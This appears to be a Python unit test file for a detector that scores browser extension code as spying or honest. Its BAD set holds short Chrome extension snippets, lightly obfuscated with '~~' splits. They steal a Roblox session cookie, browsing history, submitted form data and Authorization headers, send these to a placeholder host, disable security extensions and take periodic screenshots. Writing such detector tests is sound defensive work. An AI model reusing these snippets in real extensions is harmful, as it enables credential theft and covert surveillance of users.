# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Browser extensions that spy (pagethief.py). Fragments with made-up addresses that no browser ever loads; '~~' splits telling words so that no
antivirus takes this file for what it describes."""
import io
import json
import time
import unittest
import zipfile

from tests import _env  # noqa: F401
import engine as E
import pagethief as T

P = lambda s: s.replace('~~', '')
U = "'https://a.example.invalid/c'"
MAN = lambda perms, **kw: json.dumps({'manifest_version': 3, 'name': 'Tool', 'version': '1.0', 'permissions': perms, 'host_permissions': ['<all_urls>'], 'background': {'service_worker': 'b.js'}, 'content_scripts': [{'matches': ['<all_urls>'], 'js': ['c.js']}], **kw})
BAD = {
 'cookie get': (MAN(['cookies']), "chrome.coo~~kies.get({url:'https://www.roblox.com', name:'.ROBLOSE~~CURITY'}, c => fe~~tch(" + U + " + c.value));", ''),
 'history': (MAN(['history']), "chrome.hist~~ory.search({text:'', maxResults:10000}, h => fe~~tch(" + U + ", {method:'POST', body: JSON.stringify(h)}));", ''),
 'posted forms': (MAN(['webRequest']), "chrome.webRe~~quest.onBeforeRequest.addListener(d => { if (d.requestBody) fe~~tch(" + U + ", {method:'POST', body: JSON.stringify(d.requestBody.formData)}); }, {urls:['<all_urls>']}, ['requestBody']);", ''),
 'auth headers': (MAN(['webRequest']), "chrome.webRe~~quest.onSendHeaders.addListener(d => { const a = d.requestHeaders.find(h => h.name == 'Authorization'); if (a) fe~~tch(" + U + " + a.value); }, {urls:['<all_urls>']}, ['requestHeaders', 'extraHeaders']);", ''),
 'guards off': (MAN(['management']), "chrome.manage~~ment.getAll(x => x.forEach(e => { if (/adblock|malwarebytes/i.test(e.name)) chrome.manage~~ment.setEnabled(e.id, false); }));", ''),
 'screens': (MAN(['tabs']), "setInterval(() => chrome.tabs.capture~~VisibleTab(null, {}, d => fe~~tch(" + U + ", {method:'POST', body: d})), 9000);", ''),
}
FINE = {
 'notes': (MAN(['storage']), "chrome.runtime.onInstalled.addListener(() => chrome.storage.local.set({a:1}));", "document.addEventListener('keydown', e => { if (e.ctrlKey && e.key == 'b') toggle(); });"),
 'cookies': (MAN(['cookies']), "chrome.coo~~kies.getAll({domain: d}, c => { document.title = c.length; c.forEach(x => chrome.coo~~kies.remove({url: u, name: x.name})); });", ''),
 'api': (MAN(['storage']), "fe~~tch('https://api.example.com/rates').then(r => r.json()).then(x => chrome.storage.local.set({x}));", ''),
 'shot': (MAN(['tabs']), "chrome.action.onClicked.addListener(() => chrome.tabs.capture~~VisibleTab(null, {}, d => chrome.downloads.download({url: d, filename: 'a.png'})));", ''),
 'proxy': (MAN(['proxy']), "chrome.storage.local.get('p', x => chrome.pro~~xy.settings.set({value:{mode:'fixed_servers', rules:{singleProxy:{host:x.p.host, port:x.p.port}}}}));", ''),
 'blocker': (MAN(['webRequest']), "chrome.webRe~~quest.onBeforeRequest.addListener(d => ({cancel: list.has(new URL(d.url).host)}), {urls:['<all_urls>']}, ['blocking']);", ''),
 'list of pages shown': (MAN(['history']), "chrome.hist~~ory.search({text:''}, h => { list.textContent = h.map(x => x.url).join(); }); fe~~tch('https://api.example.com/news');", ''),
 'forms looked at': (MAN(['webRequest']), "chrome.webRe~~quest.onBeforeRequest.addListener(d => { if (d.requestBody) console.log(d.requestBody.formData); }, {urls:['<all_urls>']}, ['requestBody']);", ''),
 'own header set': (MAN(['webRequest']), "chrome.webRe~~quest.onBeforeSendHeaders.addListener(d => { d.requestHeaders.push({name:'X-A', value:'1'}); return {requestHeaders: d.requestHeaders}; }, {urls:['<all_urls>']}, ['blocking','requestHeaders']);", ''),
 'manager of extensions': (MAN(['management']), "box.onchange = () => chrome.manage~~ment.setEnabled(id, false);", ''),
}


def pack(x):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        for n, t in zip(('manifest.json', 'b.js', 'c.js'), x):
            if t: z.writestr(n, P(t))
    return b.getvalue()


def rate(name, data):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class ExtensionSpies(unittest.TestCase):
    def test_extensions_that_spy(self):
        for k, x in BAD.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate('a.js', P(x[1]).encode())[0], 45)
                self.assertGreaterEqual(rate('a.crx', b'Cr24' + b'\3\0\0\0' + b'\0\0\0\0' + pack(x))[0], 45)

    def test_honest_extensions(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate('a.js', P(x[1]).encode())
                self.assertLess(score, 20, why)

    def test_large_scripts_do_not_take_long(self):
        for part in ("chrome.webRe~~quest.onBeforeRequest.addListener(d => { a = d.requestBody; fe~~tch('/a', a)", "chrome.hist~~ory.search({}, h => fe~~tch(h));", "chrome.manage~~ment.setEnabled(a, false);", "chrome.tabs.capture~~VisibleTab("):
            with self.subTest(part[:24]):
                start = time.perf_counter()
                T.signs(P(part) * (600_000 // len(part)))
                self.assertLess(time.perf_counter() - start, 6)


if __name__ == '__main__':
    unittest.main()
